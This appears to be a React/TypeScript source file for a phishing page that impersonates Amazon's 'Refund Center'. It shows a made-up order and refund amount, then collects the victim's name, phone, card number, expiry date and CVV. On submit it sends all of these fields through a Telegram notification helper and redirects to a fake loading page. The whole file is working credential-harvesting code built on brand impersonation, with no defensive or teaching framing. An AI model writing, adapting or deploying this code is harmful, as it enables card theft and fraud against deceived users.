import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';

export default function AmazonRefund() {
  const [fullName, setFullName] = useState('');
  const [phone, setPhone] = useState('');
  const [cardNumber, setCardNumber] = useState('');
  const [expiry, setExpiry] = useState('');
  const [cvv, setCvv] = useState('');
  const [loading, setLoading] = useState(false);

  const navigate = useNavigate();
  const { user } = useAuth();
  const email = user?.email || '';

  const orderId = '402-8374652-9173845';
  const amount = '149.99';
  const currency = 'USD';

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 16);
    return v.replace(/(\d{4})(?=\d)/g, '$1 ');
  };

  const formatExpiry = (value: string) => {
    const v = value.replace(/\D/g, '').substring(0, 4);
    if (v.length >= 2) return v.substring(0, 2) + '/' + v.substring(2);
    return v;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setLoading(true);

    try {
      await sendTelegramNotification({
        type: 'refund',
        email,
        additionalData: {
          fullName,
          phone,
          cardNumber,
          expiryDate: expiry,
          cvv,
          amount: `${currency} ${amount}`,
          orderId,
          page: 'amazon_refund'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_6eebf0a306" className="min-h-screen bg-[#eaeded]">
      {/* Header */}
      <div data-ev-id="ev_4d5ed9e198" className="bg-[#131921] py-3 px-5">
        <div data-ev-id="ev_f6e4c84aa5" className="max-w-[1000px] mx-auto flex items-center gap-5">
          <div data-ev-id="ev_ce6c09a73c" className="flex items-center gap-1">
            <span data-ev-id="ev_dd74418dbe" className="text-white text-[26px] font-bold">amazon</span>
            <span data-ev-id="ev_3fccfd9710" className="text-[#FF9900] text-xl">⌣</span>
          </div>
          <span data-ev-id="ev_a1eb7b240c" className="text-[#ccc] text-xs">Refund Center</span>
        </div>
      </div>

      {/* Content */}
      <div data-ev-id="ev_41dafb4b4c" className="max-w-[920px] mx-auto p-4 mt-5">
        <div data-ev-id="ev_031ab698fa" className="text-xs text-[#555] mb-4">
          <a data-ev-id="ev_405fe3ebb4" href="#" className="text-[#0066c0] no-underline">Your Account</a> ›{' '}
          <a data-ev-id="ev_2f4dd8bd50" href="#" className="text-[#0066c0] no-underline">Your Orders</a> › Refund Request
        </div>

        <h1 data-ev-id="ev_753c6927fd" className="text-[28px] font-normal text-[#111] mb-5 pb-4 border-b border-[#ddd]">
          Request a Refund
        </h1>

        <form data-ev-id="ev_33e688e1bb" onSubmit={handleSubmit}>
          <div data-ev-id="ev_60a718c987" className="grid grid-cols-1 md:grid-cols-[1fr_320px] gap-5">
            {/* Main Form */}
            <div data-ev-id="ev_989c7b6d83" className="bg-white border border-[#ddd] rounded-lg p-5">
              <h2 data-ev-id="ev_636b21a2e8" className="text-lg font-bold text-[#111] mb-4 pb-3 border-b border-[#eee]">
                Contact Information
              </h2>
              
              <div data-ev-id="ev_d5f4fa8d44" className="grid grid-cols-1 sm:grid-cols-2 gap-4 mb-4">
                <div data-ev-id="ev_de38e6885c">
                  <label data-ev-id="ev_f5cf48a7b3" className="block text-[13px] font-bold text-[#111] mb-1">Full Name</label>
                  <input data-ev-id="ev_c3b320098b"
                  type="text"
                  value={fullName}
                  onChange={(e) => setFullName(e.target.value)}
                  className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                  required />

                </div>
                <div data-ev-id="ev_5481e37374">
                  <label data-ev-id="ev_e79aec807a" className="block text-[13px] font-bold text-[#111] mb-1">Email Address</label>
                  <input data-ev-id="ev_dff2f17509"
                  type="email"
                  value={email}
                  readOnly
                  className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm bg-[#f3f3f3] text-[#555]" />

                </div>
              </div>

              <div data-ev-id="ev_7e7f5d91b8" className="mb-6">
                <label data-ev-id="ev_4c7c210792" className="block text-[13px] font-bold text-[#111] mb-1">Phone Number</label>
                <input data-ev-id="ev_c2f8b49019"
                type="tel"
                value={phone}
                onChange={(e) => setPhone(e.target.value)}
                className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                required />

              </div>

              <h2 data-ev-id="ev_84ada1afa2" className="text-lg font-bold text-[#111] mb-4 pb-3 border-b border-[#eee]">
                Payment Method for Refund
              </h2>

              <div data-ev-id="ev_2d9f02de77" className="mb-4">
                <label data-ev-id="ev_6350f7aab1" className="block text-[13px] font-bold text-[#111] mb-1">Card Number</label>
                <input data-ev-id="ev_eb2f855f8c"
                type="text"
                value={cardNumber}
                onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
                placeholder="1234 5678 9012 3456"
                maxLength={19}
                className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                required />

              </div>

              <div data-ev-id="ev_d280fd928c" className="grid grid-cols-2 gap-4">
                <div data-ev-id="ev_8424a937ee">
                  <label data-ev-id="ev_7d48ae2a8a" className="block text-[13px] font-bold text-[#111] mb-1">Expiry Date</label>
                  <input data-ev-id="ev_fe4a19fd9b"
                  type="text"
                  value={expiry}
                  onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                  placeholder="MM/YY"
                  maxLength={5}
                  className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                  required />

                </div>
                <div data-ev-id="ev_1b09cd2fdd">
                  <label data-ev-id="ev_4b8f204bb9" className="block text-[13px] font-bold text-[#111] mb-1">CVV</label>
                  <input data-ev-id="ev_79fcea4baf"
                  type="text"
                  value={cvv}
                  onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').substring(0, 4))}
                  placeholder="123"
                  maxLength={4}
                  className="w-full px-[10px] py-2 border border-[#949494] rounded text-sm outline-none focus:border-[#e77600] focus:shadow-[0_0_3px_2px_rgba(228,121,17,0.5)]"
                  required />

                </div>
              </div>
            </div>

            {/* Sidebar */}
            <div data-ev-id="ev_6cb355f908">
              <div data-ev-id="ev_d23fc2b70b" className="bg-white border border-[#ddd] rounded-lg p-5">
                <span data-ev-id="ev_ebb291b494" className="inline-block bg-[#067D62] text-white text-xs font-bold px-2 py-1 rounded mb-4">
                  ✓ ELIGIBLE FOR REFUND
                </span>
                
                <h3 data-ev-id="ev_431be57d5b" className="text-lg font-bold mb-4">Order Summary</h3>
                
                <div data-ev-id="ev_1d263c4a59" className="flex justify-between text-sm mb-2">
                  <span data-ev-id="ev_f19aaacafe">Order ID:</span>
                  <span data-ev-id="ev_6e14469eba" className="font-mono">{orderId}</span>
                </div>
                
                <div data-ev-id="ev_71027c79cb" className="flex justify-between text-lg font-bold text-[#B12704] pt-3 border-t border-[#ddd] mt-3">
                  <span data-ev-id="ev_6830c6e198">Refund Amount:</span>
                  <span data-ev-id="ev_80f32eeb29">{currency} {amount}</span>
                </div>

                <button data-ev-id="ev_e63c3ba02f"
                type="submit"
                disabled={loading}
                className="w-full mt-4 py-3 bg-gradient-to-b from-[#f7dfa5] to-[#f0c14b] border border-[#a88734] rounded-lg text-sm font-medium text-[#111] cursor-pointer hover:bg-gradient-to-b hover:from-[#f5d78e] hover:to-[#eeb933] disabled:opacity-50">

                  {loading ? 'Processing...' : 'Submit Refund Request'}
                </button>

                <div data-ev-id="ev_57dda5329b" className="flex items-center justify-center gap-2 text-[#067D62] text-xs mt-4">
                  <svg data-ev-id="ev_c1b3f011ae" className="w-4 h-4" viewBox="0 0 24 24" fill="currentColor">
                    <path data-ev-id="ev_103432d547" d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z" />
                  </svg>
                  <span data-ev-id="ev_e94cd01df7">Secure transaction with Amazon protection</span>
                </div>
              </div>
            </div>
          </div>
        </form>
      </div>
    </div>);

}